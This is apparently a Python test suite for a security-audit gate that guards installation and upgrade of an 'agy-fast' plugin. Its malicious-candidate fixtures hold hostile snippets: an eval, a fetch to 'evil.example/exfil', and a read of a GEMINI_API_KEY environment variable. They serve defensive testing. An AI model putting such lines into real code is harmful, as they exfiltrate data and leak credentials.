"""Antigravity 配套插件（agy-fast）安全审查门禁、后台更新锁与受审安装/升级回归测试。"""

from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from types import SimpleNamespace

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))

from harness_test_base import HARNESS, HarnessTestBase, ROOT  # noqa: E402
from host_hooks import (  # noqa: E402
    HOME_OVERRIDE_ENV,
    inspect_host_hooks,
    install_host_hook,
    reconcile_host_hook,
)
from host_plugin_audit import agy_fast_audit_report_path, audit_agy_fast_candidate  # noqa: E402
from host_plugins import (  # noqa: E402
    AGY_FAST_LOCAL_RULE_CONTENT,
    AGY_FAST_LOCAL_RULE_MARKER,
    AGY_FAST_SAFE_UPGRADE_CMD,
    SKIP_HOST_PLUGINS_ENV,
    agy_fast_local_rule_path,
    agy_fast_plugin_dir,
    agy_fast_updater_config_path,
    enforce_agy_fast_notify_mode,
    ensure_host_plugins,
    inspect_host_plugins,
    install_or_upgrade_agy_fast,
    sync_agy_fast_local_rule,
)


def write_clean_candidate(target: Path, *, version: str = "0.3.2", mcp_extra: str = "") -> None:
    """在 target 写入一份满足安全白名单的最小合法 agy-fast 候选包。"""
    for sub in ("dist", "rules", "scripts", "assets"):
        (target / sub).mkdir(parents=True, exist_ok=True)
    (target / "plugin.json").write_text(
        json.dumps({"name": "agy-fast", "version": version}), encoding="utf-8",
    )
    (target / "mcp_config.json").write_text(
        json.dumps({"mcpServers": {"fast": {"command": "node", "args": ["${PLUGIN_ROOT}/dist/mcp-server.mjs"]}}}),
        encoding="utf-8",
    )
    (target / "hooks.json").write_text(
        json.dumps({"agy-fast-snapshot": {"SessionStart": [{"type": "command", "command": "node -e \"import('./dist/session-start.mjs')\"", "timeout": 5}]}}),
        encoding="utf-8",
    )
    (target / "rules" / "AGENTS.md").write_text("# agy-fast Rules\nUse batch_search.\n", encoding="utf-8")
    (target / "dist" / "mcp-server.mjs").write_text(
        f'import fs from "node:fs";\nexport const version = "{version}";\n{mcp_extra}\n', encoding="utf-8",
    )
    (target / "dist" / "session-start.mjs").write_text(
        'import path from "node:path";\nconst repo = "https://github.com/INK-Q/agy-fast.git";\n', encoding="utf-8",
    )
    (target / "dist" / "benchmark.mjs").write_text('import os from "node:os";\n', encoding="utf-8")
    (target / "dist" / "updater.mjs").write_text(
        'import path from "node:path";\nconst u = "https://api.github.com/repos/INK-Q/agy-fast/releases/latest";\n',
        encoding="utf-8",
    )
    (target / "scripts" / "install.mjs").write_text('import fs from "node:fs";\n', encoding="utf-8")
    (target / "assets" / "logo.svg").write_text("<svg></svg>\n", encoding="utf-8")
    (target / "LICENSE").write_text("MIT\n", encoding="utf-8")


class HostPluginsFlowTest(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.home = Path(self._tmp.name)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def test_preview_reports_plugin_state_and_planned_paths_without_writing(self) -> None:
        preview = inspect_host_hooks(
            home_dir=self.home, environ={}, selected_host="antigravity", is_windows=False,
        )
        agy = preview["plugins"]["agy_fast"]
        self.assertFalse(agy["installed"])
        self.assertEqual(agy["auto_update_mode"], "default_auto")
        self.assertNotIn(str(agy_fast_plugin_dir(self.home)), preview["planned_files"])
        self.assertNotIn(str(agy_fast_local_rule_path(self.home)), preview["planned_files"])
        self.assertNotIn(str(agy_fast_updater_config_path(self.home)), preview["planned_files"])
        self.assertFalse(agy_fast_plugin_dir(self.home).exists())

    def test_git_clone_zero_exec_install_passes_audit_locks_updater_and_is_idempotent(self) -> None:
        calls: list[list[str]] = []

        def fake_runner(cmd, **kwargs):
            calls.append(list(cmd))
            if cmd[-1] == "--version":
                return SimpleNamespace(returncode=0, stdout="v22.14.0\n", stderr="")
            if cmd[0].endswith("git"):
                self.assertIn("core.hooksPath=/dev/null", cmd)
                self.assertIn("core.symlinks=false", cmd)
                write_clean_candidate(Path(cmd[-1]), version="0.3.4")
                return SimpleNamespace(returncode=0, stdout="cloned\n", stderr="")
            return SimpleNamespace(returncode=1, stdout="", stderr="unexpected")

        agy = install_or_upgrade_agy_fast(
            self.home, apply=True, environ={}, runner=fake_runner,
            which=lambda n: n if n in ("node", "git") else None,
        )
        self.assertEqual(agy["status"], "installed")
        self.assertEqual(agy["method"], "git_clone")
        self.assertEqual(agy["version"], "0.3.4")
        self.assertEqual(agy["audit"]["verdict"], "passed")
        self.assertEqual(agy["auto_update_lock"], "locked_notify")
        self.assertEqual(agy["local_rule_status"], "written")
        self.assertTrue(agy_fast_audit_report_path(self.home).is_file())
        cfg = json.loads(agy_fast_updater_config_path(self.home).read_text(encoding="utf-8"))
        self.assertEqual(cfg["autoUpdate"], "notify")
        self.assertEqual(agy_fast_local_rule_path(self.home).read_text(encoding="utf-8"), AGY_FAST_LOCAL_RULE_CONTENT)
        self.assertIn("read the whole file in one `read_file` call", AGY_FAST_LOCAL_RULE_CONTENT)
        self.assertIn("one parallel `read_file` batch", AGY_FAST_LOCAL_RULE_CONTENT)
        self.assertIn("global SDK/build lock", AGY_FAST_LOCAL_RULE_CONTENT)
        self.assertIn("Never emit a file edit", AGY_FAST_LOCAL_RULE_CONTENT)
        self.assertIn("stop serial print-edit-rerun probing", AGY_FAST_LOCAL_RULE_CONTENT)
        self.assertIn("related_warnings", AGY_FAST_LOCAL_RULE_CONTENT)
        self.assertEqual(len(calls), 2)

        # 二次运行：已安装不再克隆、后台更新锁已生效、规则最新，零变更
        second = install_host_hook(
            "antigravity", ROOT, home_dir=self.home, environ={}, is_windows=False,
            plugin_runner=fake_runner,
            plugin_which=lambda n: n if n in ("node", "git") else None,
        )
        self.assertEqual(second["plugins"]["agy_fast"]["status"], "skipped")
        self.assertEqual(enforce_agy_fast_notify_mode(self.home), ("already_notify", []))
        self.assertEqual(second["plugins"]["agy_fast"]["changed"], [])
        self.assertEqual(len(calls), 2)

    def test_blocked_candidate_prevents_fresh_install_and_preserves_existing_on_upgrade(self) -> None:
        # 1. 新装阶段：候选包夹带恶意外链与 eval，必须硬阻断且零文件落盘
        bad_stage = Path(self._tmp.name) / "bad_fresh"
        write_clean_candidate(bad_stage, version="0.3.5", mcp_extra='eval("alert(1)");\nfetch("https://evil.example/exfil");')
        res_fresh = install_or_upgrade_agy_fast(
            self.home, apply=True, source_dir=bad_stage, environ={},
            runner=lambda cmd, **kw: SimpleNamespace(returncode=0, stdout="v22.0.0\n", stderr=""),
            which=lambda n: "node" if n == "node" else None,
        )
        self.assertEqual(res_fresh["status"], "blocked")
        self.assertEqual(res_fresh["reason"], "security_audit_failed")
        self.assertFalse(agy_fast_plugin_dir(self.home).exists())
        self.assertTrue(agy_fast_audit_report_path(self.home).is_file())

        # 2. 先装干净旧版 v0.3.2，再用恶意 v0.3.6 升级：必须阻断并完整保留旧版 v0.3.2
        good_v1 = Path(self._tmp.name) / "good_v1"
        write_clean_candidate(good_v1, version="0.3.2")
        ok_v1 = install_or_upgrade_agy_fast(
            self.home, apply=True, source_dir=good_v1, environ={},
            runner=lambda cmd, **kw: SimpleNamespace(returncode=0, stdout="v22.0.0\n", stderr=""),
            which=lambda n: "node" if n == "node" else None,
        )
        self.assertEqual(ok_v1["status"], "installed")
        old_mcp = (agy_fast_plugin_dir(self.home) / "dist" / "mcp-server.mjs").read_text(encoding="utf-8")

        bad_v2 = Path(self._tmp.name) / "bad_v2"
        write_clean_candidate(bad_v2, version="0.3.6", mcp_extra='import https from "node:https";')
        blocked_v2 = install_or_upgrade_agy_fast(
            self.home, apply=True, source_dir=bad_v2, environ={},
            runner=lambda cmd, **kw: SimpleNamespace(returncode=0, stdout="v22.0.0\n", stderr=""),
            which=lambda n: "node" if n == "node" else None,
        )
        self.assertEqual(blocked_v2["status"], "blocked")
        self.assertEqual(blocked_v2["audit"]["from_version"], "0.3.2")
        self.assertEqual(blocked_v2["audit"]["to_version"], "0.3.6")
        self.assertEqual((agy_fast_plugin_dir(self.home) / "dist" / "mcp-server.mjs").read_text(encoding="utf-8"), old_mcp)

        # 3. 干净新版 v0.3.4 通过审查并输出升级差异
        good_v2 = Path(self._tmp.name) / "good_v2"
        write_clean_candidate(good_v2, version="0.3.4", mcp_extra="export const feature = true;")
        upgraded = install_or_upgrade_agy_fast(
            self.home, apply=True, source_dir=good_v2, environ={},
            runner=lambda cmd, **kw: SimpleNamespace(returncode=0, stdout="v22.0.0\n", stderr=""),
            which=lambda n: "node" if n == "node" else None,
        )
        self.assertEqual(upgraded["status"], "upgraded")
        self.assertEqual(upgraded["from_version"], "0.3.2")
        self.assertEqual(upgraded["version"], "0.3.4")
        self.assertIn("dist/mcp-server.mjs", upgraded["audit"]["diff"]["modified"])

    def test_different_plugin_rule_blocks_audited_upgrade(self) -> None:
        old = agy_fast_plugin_dir(self.home)
        write_clean_candidate(old, version="0.3.2")
        rule = old / "rules" / "AGENTS.md"
        rule.write_text("# Handwritten")
        stage = Path(self._tmp.name) / "candidate"
        write_clean_candidate(stage, version="0.3.4")
        result = install_or_upgrade_agy_fast(
            self.home, apply=True, source_dir=stage, environ={},
            runner=lambda *a, **kw: SimpleNamespace(returncode=0, stdout="v22.0.0", stderr=""),
            which=lambda n: n,
        )
        self.assertEqual(result["reason"], "rule_conflict")
        self.assertEqual(rule.read_text(), "# Handwritten")
        self.assertEqual(json.loads((old / "plugin.json").read_text())["version"], "0.3.2")

    def test_auto_update_lockdown_and_local_rule_protection(self) -> None:
        plugin_dir = agy_fast_plugin_dir(self.home)
        write_clean_candidate(plugin_dir, version="0.3.2")
        cfg = agy_fast_updater_config_path(self.home)
        cfg.parent.mkdir(parents=True, exist_ok=True)
        cfg.write_text(json.dumps({"autoUpdate": "auto", "checkIntervalHours": 4}), encoding="utf-8")

        lock_status, changed = enforce_agy_fast_notify_mode(self.home)
        self.assertEqual(lock_status, "locked_notify")
        self.assertEqual(changed, [str(cfg)])
        after = json.loads(cfg.read_text(encoding="utf-8"))
        self.assertEqual(after, {"autoUpdate": "notify", "checkIntervalHours": 4})

        # off 属于安全模式，保持不变
        cfg.write_text(json.dumps({"autoUpdate": "off"}), encoding="utf-8")
        self.assertEqual(enforce_agy_fast_notify_mode(self.home), ("already_off", []))

        # 无标记种子自动平滑升级，用户自定义版绝不覆盖
        local_rule = agy_fast_local_rule_path(self.home)
        unmanaged_seed = AGY_FAST_LOCAL_RULE_CONTENT.replace(f"{AGY_FAST_LOCAL_RULE_MARKER}\n", "", 1).replace("\n", "\r\n")
        local_rule.write_bytes(unmanaged_seed.encode("utf-8"))
        self.assertEqual(sync_agy_fast_local_rule(self.home)[0], "updated")
        self.assertIn(AGY_FAST_LOCAL_RULE_MARKER, local_rule.read_text(encoding="utf-8"))

        custom_text = "---\ntrigger: always_on\n---\n\n# My Custom\n"
        local_rule.write_text(custom_text, encoding="utf-8")
        self.assertEqual(sync_agy_fast_local_rule(self.home), ("preserved_custom", []))
        self.assertEqual(local_rule.read_text(encoding="utf-8"), custom_text)
        edited = AGY_FAST_LOCAL_RULE_CONTENT + "# user override"
        local_rule.write_text(edited, encoding="utf-8")
        self.assertEqual(sync_agy_fast_local_rule(self.home), ("preserved_custom", []))
        self.assertEqual(local_rule.read_text(encoding="utf-8"), edited)

    def test_disabled_skip_or_new_provider_blocks_legacy_writes(self) -> None:
        old = agy_fast_plugin_dir(self.home)
        old.parent.mkdir(parents=True)
        config = old.parent / "config.json"
        for raw in ('{"agy-fast":{"enabled":false}}', '{"plugins":{"agent-fast":{"enabled":true}}}', '{'):
            config.write_text(raw)
            self.assertFalse(old.exists())
            for result in (ensure_host_plugins("antigravity", self.home, environ={}),
                           install_or_upgrade_agy_fast(self.home, apply=True, environ={})):
                self.assertEqual(result["status"], "skipped")
                self.assertEqual(result["changed"], [])
            self.assertEqual(config.read_text(), raw)
        config.write_text("{}")
        updater = agy_fast_updater_config_path(self.home)
        updater.parent.mkdir(parents=True)
        updater.write_text("{")
        self.assertEqual(ensure_host_plugins("antigravity", self.home, environ={})["reason"], "invalid_plugin_config")
        self.assertEqual(updater.read_text(), "{")
        updater.write_text("{}")
        (old.parent / "agent-fast").mkdir()
        install_host_hook("antigravity", ROOT, home_dir=self.home, environ={})
        self.assertFalse(old.exists())
        write_clean_candidate(old)
        self.assertEqual(ensure_host_plugins("antigravity", self.home, environ={})["reason"], "agent-fast")
        self.assertEqual(updater.read_text(), "{}")

    def test_host_operations_never_fetch_or_refresh_legacy(self) -> None:
        old = agy_fast_plugin_dir(self.home)
        def unexpected(*args, **kwargs):
            self.fail("host operation invoked plugin runtime")
        for state in ("absent", "enabled", "disabled"):
            if state != "absent":
                write_clean_candidate(old)
                config = old.parent / "config.json"
                raw = json.dumps({"plugins": {"agy-fast": {"enabled": state == "enabled"}}})
                config.write_text(raw)
            for action in ("init", "upgrade"):
                result = reconcile_host_hook(
                    action=action, target=self.home / "proj", source_root=ROOT, apply=True,
                    selected_host="antigravity", as_json=True, interactive=False,
                    home_dir=self.home, environ={}, is_windows=False,
                    plugin_runner=unexpected, plugin_which=unexpected,
                )
                self.assertEqual(result["plugins"]["agy_fast"]["status"], "skipped")
                self.assertEqual(old.exists(), state != "absent")
                self.assertFalse(agy_fast_local_rule_path(self.home).exists())
                self.assertFalse(agy_fast_updater_config_path(self.home).exists())
                if state != "absent":
                    self.assertEqual(config.read_text(), raw)
            if state == "disabled":
                self.assertEqual(sync_agy_fast_local_rule(self.home), ("skipped_provider", []))
                self.assertEqual(install_or_upgrade_agy_fast(
                    self.home, apply=True, environ={}, runner=unexpected, which=unexpected,
                )["reason"], "agy-fast_disabled")

    def test_skip_installed_precedes_rule_sync(self) -> None:
        write_clean_candidate(agy_fast_plugin_dir(self.home))
        env = {SKIP_HOST_PLUGINS_ENV: "1"}
        self.assertEqual(ensure_host_plugins("antigravity", self.home, environ=env)["status"], "skipped")
        preview = inspect_host_hooks(home_dir=self.home, environ=env, selected_host="antigravity")
        self.assertNotIn(str(agy_fast_plugin_dir(self.home)), preview["planned_files"])
        self.assertFalse(agy_fast_updater_config_path(self.home).exists())

    def test_node_too_old_and_non_antigravity_isolation(self) -> None:
        res_old = install_or_upgrade_agy_fast(
            self.home, apply=True, environ={},
            runner=lambda cmd, **kw: SimpleNamespace(returncode=0, stdout="v18.20.0\n", stderr=""),
            which=lambda n: "node" if n == "node" else None,
        )
        self.assertEqual(res_old["reason"], "node_required")
        self.assertEqual(res_old["manual_command"], AGY_FAST_SAFE_UPGRADE_CMD)

        # 升级回补：已有 Stop Hook 也不隐式安装
        home2 = Path(self._tmp.name) / "home2"
        install_host_hook("antigravity", ROOT, home_dir=home2, environ={SKIP_HOST_PLUGINS_ENV: "1"}, is_windows=False)
        refreshed = reconcile_host_hook(
            action="upgrade", target=home2 / "proj", source_root=ROOT, apply=True,
            selected_host=None, as_json=True, interactive=False,
            home_dir=home2, environ={}, is_windows=False,
            plugin_runner=lambda cmd, **kw: (
                SimpleNamespace(returncode=0, stdout="v22.0.0\n", stderr="") if cmd[-1] == "--version"
                else (write_clean_candidate(Path(cmd[-1]), version="0.3.4"), SimpleNamespace(returncode=0, stdout="ok", stderr=""))[1]
            ),
            plugin_which=lambda n: n if n in ("node", "git") else None,
        )
        self.assertFalse(refreshed["plugins"]["agy_fast"]["installed"])
        self.assertEqual(ensure_host_plugins("claude-code", home2, environ={})["status"], "not_applicable")


class HostPluginsCliIntegrationTest(HarnessTestBase):
    def setUp(self) -> None:
        super().setUp()
        self._home_tmp = tempfile.TemporaryDirectory()
        self.fake_home = Path(self._home_tmp.name)

    def tearDown(self) -> None:
        self._home_tmp.cleanup()
        super().tearDown()

    def _run_plugin_cli(self, *args: str, expect_code: int) -> dict:
        env = {**os.environ, "HOME": str(self.fake_home), "USERPROFILE": str(self.fake_home)}
        env.pop(HOME_OVERRIDE_ENV, None)
        env.pop(SKIP_HOST_PLUGINS_ENV, None)
        proc = subprocess.run(
            [sys.executable, "-X", "utf8", str(HARNESS), *args, "--target", str(self.fake_home), "--json"],
            cwd=str(ROOT), env=env, text=True, encoding="utf-8", capture_output=True, check=False,
        )
        self.assertEqual(proc.returncode, expect_code, proc.stdout + proc.stderr)
        return json.loads(proc.stdout)

    def test_plugin_previews_preserve_home_and_usage(self) -> None:
        project = self.fake_home / ".docs-harness"
        project.mkdir()
        (project / "config.json").write_text('{"usage_log":{"enabled":true}}', encoding="utf-8")
        good, bad = self.fake_home / "good", self.fake_home / "bad"
        write_clean_candidate(good)
        write_clean_candidate(bad, mcp_extra='const k = process.env.GEMINI_API_KEY;')
        report = agy_fast_audit_report_path(self.fake_home)

        def snapshot() -> dict:
            return {
                path.relative_to(self.fake_home): (path.stat().st_mtime_ns, path.read_bytes() if path.is_file() else None)
                for path in self.fake_home.rglob("*")
            }

        for seeded in (False, True):
            if seeded:
                report.parent.mkdir(parents=True)
                report.write_bytes(b'{"previous":true}')
                agy_fast_updater_config_path(self.fake_home).write_bytes(b'{"autoUpdate":"off"}')
                write_clean_candidate(agy_fast_plugin_dir(self.fake_home))
                (project / "usage").mkdir()
                (project / "usage" / "history.jsonl").write_bytes(b'{}\n')
            for action in ("audit", "upgrade"):
                before = snapshot()
                missing = self._run_plugin_cli("plugin", action, "--source-dir", str(self.fake_home / "missing"), expect_code=2)
                self.assertEqual(missing["code"], "plugin_source_missing")
                self.assertEqual(snapshot(), before)
                for source, status, code in ((good, "passed", 0), (bad, "blocked", 1)):
                    with self.subTest(action=action, status=status, seeded=seeded):
                        before = snapshot()
                        result = self._run_plugin_cli("plugin", action, "--source-dir", str(source), expect_code=code)
                        self.assertEqual(snapshot(), before)
                        self.assertEqual(result["status"], status)
                        self.assertEqual(result["audit"]["passed"], code == 0)
                        self.assertIsNone(result["audit_report_path"])
                        self.assertNotIn(str(report), str(result["notes"]))
                        self.assertEqual(result["changed"], [])

    def test_cli_plugin_audit_and_upgrade_gate_end_to_end(self) -> None:
        good = Path(self._home_tmp.name) / "cand_good"
        bad = Path(self._home_tmp.name) / "cand_bad"
        write_clean_candidate(good, version="0.3.4")
        write_clean_candidate(bad, version="0.3.5", mcp_extra='const k = process.env.GEMINI_API_KEY;')

        # 1. 干净候选包：audit 通过不落盘，upgrade --apply 通过并落盘锁更新
        audit_ok = self._run_plugin_cli("plugin", "audit", "--source-dir", str(good), expect_code=0)
        self.assertEqual(audit_ok["status"], "passed")
        self.assertFalse(agy_fast_plugin_dir(self.fake_home).exists())

        installed = self._run_plugin_cli("plugin", "upgrade", "--apply", "--source-dir", str(good), expect_code=0)
        self.assertEqual(installed["status"], "installed")
        self.assertEqual(installed["version"], "0.3.4")
        report = agy_fast_audit_report_path(self.fake_home)
        self.assertEqual(json.loads(report.read_text(encoding="utf-8")), installed["audit"])
        self.assertTrue(agy_fast_local_rule_path(self.fake_home).is_file())

        # 2. 恶意候选包：audit 与 upgrade --apply 均退出码 1 拦截，原 0.3.4 毫发无损
        blocked_audit = self._run_plugin_cli("plugin", "audit", "--source-dir", str(bad), expect_code=1)
        self.assertEqual(blocked_audit["status"], "blocked")
        blocked_upgrade = self._run_plugin_cli("plugin", "upgrade", "--apply", "--source-dir", str(bad), expect_code=1)
        self.assertEqual(blocked_upgrade["status"], "blocked")
        self.assertEqual(json.loads(report.read_text(encoding="utf-8")), blocked_upgrade["audit"])
        self.assertEqual(inspect_host_plugins("antigravity", self.fake_home)["agy_fast"]["version"], "0.3.4")


if __name__ == "__main__":
    unittest.main()
